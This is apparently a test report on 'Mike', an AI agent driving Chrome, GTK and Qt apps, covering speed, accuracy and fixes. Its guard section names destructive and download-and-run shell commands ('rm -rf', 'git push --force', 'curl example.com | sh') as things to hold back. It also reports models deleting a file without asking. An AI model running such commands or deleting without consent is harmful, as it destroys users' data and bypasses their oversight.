# Mike on web pages, GTK and Qt

Mike was tried on Olo's Chrome and on GTK and Qt apps on 29 December 2026,
on an Agent Screen of its own (`mike-web`, 1440 × 900 at 1×), on the
MacBook Pro (M1 Pro) under Fedora Asahi. The first run, from 19:47 to
20:10, used the build of commit b4c7f6f. The second, from 20:45 to 21:05,
used the changes described below. Every `mike say` ran with `--fast-only
--dry-run` and `XDG_STATE_HOME` in a scratch folder, so no model was
asked, Mike did nothing on the screen, and the person's journal got none
of these commands. Choices that looked right were then done with
`olo-screen` itself, with the arguments Mike gives it.

Pages, in the screen's own Chrome (`olo-chrome`): Wikipedia's BeOS article
(at the top, scrolled down, and with its Languages dialog open),
rust-lang.org and the Rust Playground, Hacker News, and DuckDuckGo with its
results for “rust programming language”. Apps: GNOME Calculator (GTK 4 and
libadwaita), the GTK 3 demo and widget factory, KWrite and KCharSelect
(Qt 6). GNOME Text Editor was left out because it reopens the person's
drafts, and file managers because they show the person's home.

## The screens

Measured in the first run, when `mike screen` read the focused window's
`tree --json --visible-only` and its `menus` side by side. “Cut” counts the
widget lines past the limit of 150. Tree times are the middle of 7 runs of
`olo-screen tree mike-web --window N --json --visible-only`.

| Page or app | Toolkit | Screen text (characters) | About tokens | Widgets | Cut | `mike screen` read | Tree read |
| --- | --- | --- | --- | --- | --- | --- | --- |
| Wikipedia, BeOS, top | Chrome | 3,931 | 982 | 107 | 0 | 53 ms | 32 ms (64 right after loading) |
| the same, Languages dialog open | Chrome | 5,622 | 1,405 | 207 | 54 | 46 to 115 ms | |
| rust-lang.org | Chrome | 2,399 | 599 | 34 | 0 | 8 ms | |
| Rust Playground | Chrome | 2,254 | 563 | 27 | 0 | 15 ms | |
| Hacker News | Chrome | 7,329 | 1,832 | 320 | 82 | 37 ms | 16 ms |
| DuckDuckGo | Chrome | 2,804 | 701 | 27 | 0 | 18 ms | |
| DuckDuckGo results | Chrome | 6,037 | 1,509 | 109 | 0 | 182 ms | 179 ms |
| GNOME Calculator | GTK 4 | 2,285 | 571 | 46 | 0 | 94 ms | 130 ms (71 to 235) |
| gtk3-widget-factory | GTK 3 | 1,711 | 427 | **0** | | 140 ms | |
| GTK 3 demo | GTK 3 | 3,348 | 837 | 64 | 0 | 49 ms | 48 ms |
| KWrite, a new document | Qt 6 | 2,233 | 558 | 31 | 0 | 38 to 126 ms | 46 ms |
| KCharSelect | Qt 6 | 3,531 | 882 | 167 | 14 | 61 ms | 53 ms |
| Olo's own apps ([MEASURED.md](MEASURED.md)) | Olo | | | | | | 2 ms |

- Every screen text started with the same Apps line: 1,433 characters for
  112 apps. That was 19% of Hacker News's text and 59% to 64% of the text
  for rust-lang.org, GNOME Calculator and KWrite.
- `menus` gives nothing for any of them. Chrome answers with no entries
  (and refuses `--window`), and GNOME Calculator and KWrite give no menus.
  So the model has no menu command to invoke on the web or in GTK and Qt
  apps.
- Reading takes 8 to 190 ms on the web and 25 to 235 ms over AT-SPI,
  against 2 ms for Olo's own apps. In `mike hear` the read runs beside
  speech to text (50 to 90 ms), so on these programs the read is usually
  the longer of the two.
- Acting is slower too. With `OLO_SCREEN_QUICK=1` a click by name took 255
  to 383 ms and a key 209 to 319 ms, against 73 to 75 ms for a quick key in
  Olo's apps, as the quick answer reads the focus through the same slow
  tree. From the end of speech to a fast-path action would take about 0.3
  to 0.55 s on these programs (added up from the parts, not timed whole),
  against 0.1 to 0.35 s measured on Olo's apps.

In the second run Mike reads the focused window's whole tree (4 below),
which takes about as long: on Wikipedia, 244 KB in 30 to 80 ms (middle 40)
against 28 KB in 30 to 50 ms (middle 40) with `--visible-only`. Where the
screen text went wrong, it now reads:

- With the Languages dialog open: 5,599 characters (about 1,400 tokens),
  the dialog's 56 lines first and none cut, with no nameless
  `ListBoxOption` lines (31 before). Before, the dialog started at widget
  line 109 and 54 of its lines were cut.
- Hacker News: the list reaches story 17 of the 21 in view, with 39 lines
  cut, where it stopped at story 13 with 82 cut. Each story still takes
  eight lines (its two rows, the vote arrow, the title, the site, the
  poster, the age and the comments), so 150 lines can't hold 21.
- With a menu open, the window that has it is read, and its menu comes
  first: KWrite's File menu with its items, and GNOME Calculator's main
  menu (six items without names, a GTK bug, below). Before, the screen
  text said “No window has the focus.” and listed no widgets.

## What the fast path chose

The same 190 commands in both runs, each said to a screen in a known
state. Verdicts:

- **right**: the right action, with the arguments `olo-screen` needs;
- **right but failed**: the right choice, which `olo-screen` then did
  wrongly or refused;
- **wrong**;
- **left**: rightly left to the model (two things of that name in view,
  nothing of it in view, or a choice to make);
- **missed**: left to the model though the screen had one clear answer.

| Screen | Commands | Right | Right but failed | Wrong | Left | Missed |
| --- | --- | --- | --- | --- | --- | --- |
| Wikipedia, at the top and scrolled | 26 | 8 → 18 | 1 → 0 | 1 → 0 | 8 → 8 | 8 → 0 |
| Wikipedia's Languages dialog | 8 | 4 → 6 | 0 → 0 | 1 → 0 | 3 → 2 | 0 → 0 |
| rust-lang.org and the Rust Playground | 30 | 13 → 28 | 1 → 0 | 2 → 0 | 2 → 2 | 12 → 0 |
| Hacker News | 18 | 8 → 13 | 1 → 0 | 0 → 0 | 5 → 5 | 4 → 0 |
| DuckDuckGo and its results | 25 | 13 → 21 | 0 → 0 | 2 → 0 | 2 → 4 | 8 → 0 |
| GNOME Calculator | 18 | 10 → 14 | 0 → 0 | 0 → 0 | 4 → 4 | 4 → 0 |
| KWrite and KCharSelect | 40 | 18 → 28 | 1 → 0 | 1 → 0 | 8 → 9 | 12 → 3 |
| GTK 3 demo | 14 | 2 → 4 | 8 → 8 | 0 → 0 | 2 → 1 | 2 → 1 |
| Switching windows and tabs | 11 | 5 → 9 | 0 → 0 | 1 → 0 | 2 → 2 | 3 → 0 |
| **All** | **190** | **81 → 141** | **12 → 8** | **8 → 0** | **36 → 37** | **53 → 4** |

- The eight that still fail are the GTK 3 demo's, whose places are off by
  its window's shadow (Olo, below). Checked again at 21:00: a click on the
  Source tab left Info selected.
- The four misses: in KWrite, “Click the text field.” (a field named after
  its document, said by its kind alone), and “Select all.” and “Quit.”
  (Qt apps give `menus` nothing, and Mike has keys for Chrome only); in
  the GTK 3 demo, “Source tab.” (a tab's name and kind without a verb).
- Left to the model: two links of the name in view (“Click Be Inc.”,
  “Nederlands”, “Open BeBox”: Chrome's links carry no address, so nothing
  says both go to one page), what is out of view (“Click more.”), and
  choices (“Click the first link.”, “Choose German.”, “Type hello.” with
  nothing focused).
- Three screens differed in the second run, and their commands are
  counted as in the first run's state. Español had joined the dialog's
  suggested languages after the first run opened the Spanish article, so
  two Español links showed and “Click Español.” was left to the model; on
  the first run's saved screen it clicks the one link (test
  `web_dialog_and_tabs`). Hacker News showed one “4 hours ago”, which
  Mike clicked, and “Click 5 hours ago.”, with five in view, was left.
  KWrite's Undo was on, and “Undo.” clicked it.
- New in the second run: with KWrite's File menu reaching below its window
  (a document open, a menu 589 points tall in a window 480 tall), Close
  Orphaned, Close Window, File Actions and Quit aren't listed, and
  `olo-screen` refuses to click them (Olo, below). On the welcome page the
  menu fits and “Quit.” works.

## What changed in Mike

The first run's list of changes, in its order. Its item 13, the Apps line
sent once, belongs to `src/claude.rs` and isn't part of this.

1. **A thing and the same-named thing inside it are one.**
   `WindowTree::widgets` (`src/screen.rs`) gives both what the fast path
   matches and what the screen text lists. It folds a named node into the
   nearest listed node of the same name around it and keeps the inner one
   (the Link in a ListItem, the ToggleButton in GNOME Calculator's
   Button), except that a Row keeps its Cells and something to act on
   stays over something that isn't. Evidence: 13 misses now right (Click
   Talk, Donate, View history, Install, Learn, Blog, login, images, more,
   Rust Programming Language, main menu, Open the main menu, basic).
2. **Chrome's commands as keys.** `CHROME_KEYS` (`src/screen.rs`) gives a
   `google-chrome` window with no menus Back (Cmd+[), Forward (Cmd+]),
   Reload (Cmd+R), New Tab (Cmd+T), Close Tab (Cmd+W), Reopen Closed Tab,
   New Window, Open Location (Cmd+L), Find, Find Next, Find Previous, Zoom
   In (Cmd+=), Zoom Out, Actual Size, Bookmark This Tab, History,
   Downloads, Enter Full Screen, and the page's Select All, Copy, Cut,
   Paste, Undo and Redo, with Dutch names too. The fast path matches them
   as it matches menu commands, and the screen text lists them for the
   model the way it lists menus. “Close.” with tabs is Close Tab. Close
   Window is left out, so that no short command closes every tab. The
   `press_keys` description says that Olo's keys are a Mac's in every app:
   Cmd+[ goes back in Chrome, never Alt+Left, which moves a word.
   Evidence: 11 misses (Go back, Reload, New tab, Zoom in, Close the tab,
   Select all, Undo and others) and both wrong “Close.” now right.
3. **Chrome's tabs.** `Node` keeps `command`, and a target whose node has
   no place but a command goes without `--window` (`Widget::target`),
   which `olo-screen` needs for a tab. “Switch to”, “go to” and “click”
   take a tab of the focused window by its title or part of it. Evidence:
   both tab clicks that failed (done again: the tab came to the front),
   and five misses.
4. **Indexes as `olo-screen` counts them.** `Screen::context` reads the
   focused window's whole tree (`tree --window W --json`),
   `WindowTree::shows` decides what is in view by `--visible-only`'s rule,
   and each widget gets the index `olo-screen` would give it: by role and
   name (or value, or by role alone for one without a name), counted over
   every node with a place or a command, leaving out a node that repeats
   the one before it. The fast path now clicks a repeated name with its
   index, and the model is told that `index=N` counts the window's whole
   tree, shown or not. Evidence: on the scrolled article, “Click edit.”
   gives `--index 1` and was done (the editor opened, where the first
   run's click was refused), and “Click PowerPC.” gives `--index 3`
   (test `counts_what_is_out_of_sight`).
5. **With a menu open, the window that has it is spoken to.**
   `Context::spoken_to` takes the focused window, else the one with
   popups. Evidence: with KWrite's File menu open, five misses and a
   failed “Close window.” now right (test `open_menu`), and GNOME
   Calculator's main menu is read.
6. **What is in front comes first.** Widgets in a shown Dialog,
   AlertDialog, Menu or PopupMenu are listed before the rest; “Close.”,
   “Close the dialog.” and “Close the menu.” press Esc; and a name in front
   beats the same name behind it (KWrite's menu item New, not the
   toolbar's New). Evidence: the Languages dialog, listed first with
   nothing cut, and “Close.”, which pressed Esc where it had closed Chrome
   and its four tabs.
7. **“Open” on a page is one click.** “Open” takes links, tabs, buttons
   and a menu bar's menus with one click, and double-clicks only list
   items and cells that aren't on a web page. It starts an app only when
   no window of that name is open. Evidence: “Open the Playground.” (a
   double click on a page before), “Open Europe's Electricity.”, “Open the
   Source tab.”, “Open tools.”, “Open the Edit menu.”, “Open file.”, “Open
   Chrome.” (it started a second Chrome before) and “Open the
   calculator.”.
8. **GTK, Qt and Chrome windows belong to their apps.**
   `apps::program_of` turns a window's app id into its program: `olo-chrome`
   for `google-chrome` windows, and for a GTK or Qt app the `Exec` of the
   desktop entry of that name (`org.gnome.Calculator`, `org.kde.kwrite`).
   Evidence: “Open Chrome.”, “Switch to Chrome.” and “Open Google Chrome.”
   switch to its window.
9. **Typing only where text goes.** The fast path types when the first
   focused node takes text (a TextInput, MultilineTextInput, SearchInput,
   PasswordInput, ComboBox, SpinButton or Terminal), or when nothing is
   focused in one of Olo's own apps, which don't all say where their focus
   is. Evidence: “Type hello.” on Wikipedia and on KWrite's welcome page,
   wrong before, is left to the model.
10. **“Search for X” with one search field.** With exactly one field to
    search with (a SearchInput, or a TextInput or ComboBox whose name has
    “search” or “zoek”), the plan sets it to X and then presses Enter:
    `Plan` has `then`, the actions after the first. “Search.” said alone no
    longer clicks DuckDuckGo's mode switch, as a radio button already on
    isn't something to click. Evidence: two misses and two wrong.
11. **What has no name.** A nameless node around one named thing to act on
    is left out (the ListBoxOption around each language's link), a run of
    three or more nameless siblings of one role is one line (`Row ×20,
    without names` on Hacker News), and a nameless node nobody acts on (a
    List, a Main, a Navigation without a name) isn't listed. Evidence: the
    dialog's 31 ListBoxOption lines are gone, and with 1 above, the screen
    texts of the GTK 3 demo and KCharSelect are 18% and 15% shorter (2,742
    and 3,019 characters, from 3,348 and 3,531).
12. **Names said in part.** A widget, tab or field whose name holds every
    word said, in order, is taken when it is the only one, at 0.86 (a
    whole name scores 1, and the fast path needs 0.85). A thing whose name
    holds another's whole name is taken to be around it (a search result's
    list item around its link), and words that only say a kind (“click
    tab”) name nothing. Evidence: “Click Getting started.”, “Click the
    search field.”, “the BeOS tab”, “Go to Wikipedia.” and “Open Europe's
    Electricity.”.
14. **Small ones.** ButtonMenu (Qt) is a button; “comma” is the comma
    key; “press” takes cells; a button said whole is found even when its
    name starts with a verb (“Open File...”); the marks that only set the
    text's direction are dropped from names (GNOME Calculator's brackets
    key was `"\u{200e}( )"`); only the first focused node is marked
    focused, as `olo-screen` reads the focus; and when a Chrome page's
    Document has no size, the screen text says that the page's widgets
    can't be read and that Cmd+R brings them back.

### From the multi-step tasks

The paid tasks on Tracker, StyledEdit, DeskCalc and Terminal
(`work/tasks-1798572324.json`) led to four more changes:

- **Delete and Backspace in a file manager.** Asked to delete
  old-notes.txt, Haiku, Sonnet and Opus each selected it and pressed
  Delete, which moves it to the Trash, and nobody was asked: Tracker's
  menu gives Move to Trash as Cmd+Backspace, and the guard judged keys by
  menu shortcuts only. Now `guard::risky` holds back Delete and Backspace,
  unless a field has the focus, when an enabled menu command uses either
  key, and in a file manager's window with something selected.
- **Shell commands typed into a terminal** that delete, move or
  overwrite files, run as the superuser, push or throw away Git work, or
  pipe into a shell (`rm`, `rmdir`, `shred`, `mv`, `dd`, `truncate`,
  `mkfs`, `sudo`, `doas`, `git push`, `git reset --hard`, `git clean`, or
  a pipe into `sh` or `bash`) need the person's yes. They are judged as
  typed, with or without their Return, as a Return pressed later can't be
  tied to them. On `mike-web`, these were held back:
  “Type rm -rf backup.”, “Type git push --force.” and
  “Type curl example.com | sh.”; “Type ls -la.” went ahead.
- **A newline presses Return.** Text with newlines is typed in pieces
  with `key Enter` between them, as `olo-screen type --stdin` drops a
  newline at the end (Olo, below).
- **Each step is judged on the screen after the last.** The model's loop
  reads the screen again after every action, so the guard sees a file
  that the step before selected, and the indexes in the text after a step
  are exact. A command has 20 steps unless `MIKE_MAX_STEPS` says
  otherwise (8 before). And “Trash it.” no longer goes to the Trash
  folder: a place in the Go menu takes no words like “it”.

## For Olo's authors

These are in `olo-screen` and Chrome's extension, not in Mike, but they
decide how well any agent does with these programs.

1. **GTK 3 windows with client-side shadows are read off by the shadow.**
   The GTK 3 demo's AT-SPI frame is 852 × 699 for a window of 800 × 647,
   so every place in its tree is about 25 points too low and too far
   right. After `olo-screen run NAME gtk3-demo`, `click --role Cell --name
   Assistant` selects Benchmark, the row below, and `click --role Tab
   --name Source` lands in the text under the tabs.
2. **A GTK 3 window whose frame has no title and is bigger than its window
   gets no tree.** gtk3-widget-factory's frame is `''`, 1344 × 784, for a
   window “gtk3-widget-factory” of 1292 × 732, and `tree_by` matches
   neither title nor size. A program with one window and one frame could
   take it anyway, as only the shadow differs.
3. **GTK 4's popover menu items have no names over AT-SPI.** With GNOME
   Calculator's main menu open, `tree` has `MenuItem`s and
   `MenuItemRadio`s without names, where the picture shows New Window,
   Clear History, Automatic, Fixed and the rest. Corrected on 30 December
   2026: this is GTK's bug, seen here with GTK 4.22.5 and in a plain GTK 4
   window too. `labelled-by` points at the item's label, a valid object
   whose presentation role leaves its name empty. GTK 4.24.2 has the fix
   (https://gitlab.gnome.org/GNOME/gtk/-/merge_requests/10510), the 4.22
   branch doesn't. `org.a11y.atspi.Text.GetText` on the label still gives
   its text.
4. **No menus for GTK and Qt apps.** `menus` gives none for GNOME
   Calculator or KWrite. Qt's menu items have names once a menu is open
   (KWrite's File menu: New, New Window, Open…, Save All, …, Quit),
   without their keys. Reading menu bars over AT-SPI, and invoking through
   its Action interface, would give these apps' commands to `menus` and
   `invoke`.
5. **A Qt menu taller than its window loses the items below the window.**
   In KWrite with a document open, the File menu is 589 points tall in a
   window 480 tall. `windows` lists the menu's frame under the window's
   `popups`, but `tree --visible-only` drops Close Orphaned, Close Window,
   File Actions and Quit, and `click --role MenuItem --name "File Actions"
   --window 3` answers “could not bring role MenuItem, name "File Actions"
   into view”. Over AT-SPI the menu is inside the window's own tree, so
   `with_popups` (`apps/screen/src/main.rs`) finds no tree of the menu's
   size to give the frame to, and the tree's `popups` stays empty. Giving
   a window's popup frames to the `PopupMenu` or `Menu` nodes already in
   its tree would let both see the items.
6. **`type --stdin` drops a newline at the end.** In Olo's Terminal,
   `printf 'touch /var/tmp/x/a\n' | olo-screen type NAME --stdin` types
   the command without its Return, so it doesn't run
   (`text.strip_suffix('\n')` in `apps/screen/src/main.rs`, there for the
   newline `echo` adds). With two newlines at the end, one Return is
   typed. A newline inside the text, or at the end of text given on the
   command line, is typed as Return. An agent that sends a command and
   its Return through standard input loses the Return.
7. **With a menu open, no window has the focus.** `windows` reports none
   focused while KWrite's File menu or GNOME Calculator's main menu is
   open, so `olo-screen close` without `--window` fails then.
8. **`--index` counts the whole window, `--visible-only` lists what is in
   view.** An agent that numbers what it sees clicks the wrong one when an
   earlier copy of the name is out of view (Wikipedia's PowerPC links),
   and a click with no index on a name whose first copy is scrolled away
   is refused (“cannot tell which role Link, name "edit" to follow while
   scrolling”). If `tree --visible-only` gave each node's index, agents
   could read it rather than count the whole tree.
9. **Wikipedia's search takes Chrome's page tree away until a reload.**
   `olo-screen run NAME olo-chrome https://en.wikipedia.org/wiki/BeOS`,
   then `olo-screen click NAME --role Link --name Search`: from then on
   the tree has the window and its tabs only (the Document is there with
   height 0, so `--visible-only` drops it), after Esc as well, and Cmd+R
   brings it back. Seen twice. `background.js` swallows the error (`try {
   … } catch {}` around `executeScript`), so one frame or node that fails
   loses the whole page.
10. **Chrome's links carry no address.** The Document has its URL as its
    value, but a link has none, so nothing says that two links of one
    name (“BeBox” twice in view) go to the same page.
11. **`--visible-only` on the web keeps what is under Chrome's toolbar:**
    6 of 76 nodes on a scrolled page were wholly above the page's top.
12. **Quick answers are slow for these programs,** 210 to 380 ms, as the
    focus is read through the whole tree.
13. Withdrawn on 30 December 2026: `olo-screen key NAME 8` was said not
    to enter a digit in GNOME Calculator where `type` does. With the
    display focused, `key 8` enters it in all five modes. With a button
    focused, as after closing the main menu with Esc, neither does, and
    `type` says that the keys went to a ToggleButton.

## Fixtures

In `tests/fixtures`, each a `windows`, `tree` and `menus` file, read by
`Context::from_files` like the others. They hold no paths under /home, no
user names and no accounts; the windows are those on the `mike-web`
screen. The menus files are empty, as GNOME Calculator, KWrite and Chrome
give none. The first four were read with `--visible-only`, as Mike read
then; the last two are whole trees, as Mike reads now.

- `web-wikipedia-*`: Chrome with one tab, BeOS's article at the top. Test
  `web_page` (Talk, View history, Back, Reload, “Close.” as Close Tab,
  nothing to type into, two Be Inc. links), and the screen text in
  `lists_each_thing_once_and_what_is_in_front_first`.
- `web-wikipedia-languages-*`: the same article with its Languages dialog
  open and the focus in the dialog's search field. Chrome has four tabs,
  and GNOME Calculator, KWrite, the GTK 3 demo and KCharSelect are open
  beside it. Test `web_dialog_and_tabs` (“Close.” as Esc, Español, tabs by
  part of their titles, “Open Chrome.” as its window, “Search for
  Nederlands.” as the field set and Enter), and the dialog first in the
  screen text.
- `gtk-calculator-*`: GNOME Calculator (GTK 4) in basic mode. Test
  `gtk_and_qt_apps` (the main menu, the comma, typing), and the brackets
  key's name in the screen text.
- `qt-kwrite-*`: KWrite (Qt 6) with a new document holding “hello world”
  and seven widgets marked focused. Test `gtk_and_qt_apps` (UTF-8, the
  Edit menu, typing), and one focus in the screen text.
- `web-wikipedia-scrolled-*`: the article scrolled 1,300 points. Test
  `counts_what_is_out_of_sight`.
- `qt-kwrite-menu-*`: KWrite's welcome page with its File menu open and
  no window focused. Test `open_menu`, and the menu first in the screen
  text.
